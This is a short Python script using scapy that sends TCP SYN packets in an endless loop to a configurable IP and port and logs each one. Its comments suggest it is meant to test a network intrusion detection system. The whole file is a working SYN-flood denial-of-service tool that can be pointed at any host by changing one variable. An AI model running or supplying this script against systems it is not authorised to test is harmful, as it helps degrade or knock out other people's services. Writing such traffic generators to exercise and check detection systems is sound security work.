from scapy.all import *
import time
import logging

# Define the target IP and port
target_ip = "127.0.0.1"  # Change to your NIDS host IP
target_port = 80          # Change to your NIDS monitored port

# Configure logging
logging.basicConfig(
    filename='syn_flood.log',  # Log file name
    level=logging.INFO,         # Log level
    format='%(asctime)s - %(levelname)s - %(message)s'
)

def send_syn_flood():
    print(f"Starting SYN flood attack on {target_ip}:{target_port}")
    packet_count = 0  # Counter for the number of packets sent
    try:
        while True:
            # Craft a SYN packet
            ip = IP(dst=target_ip)
            tcp = TCP(dport=target_port, flags='S')
            packet = ip/tcp
            
            # Send the packet
            send(packet, verbose=False)
            packet_count += 1
            
            # Log the packet sent
            log_message = f"Packet {packet_count} sent: {packet.summary()}"
            print(log_message)  # Print to console
            logging.info(log_message)  # Log to file
            
            time.sleep(0.1)  # Adjust the interval as needed
            
    except KeyboardInterrupt:
        print("Attack stopped.")
        logging.info("Attack stopped.")

if __name__ == "__main__":
    send_syn_flood()



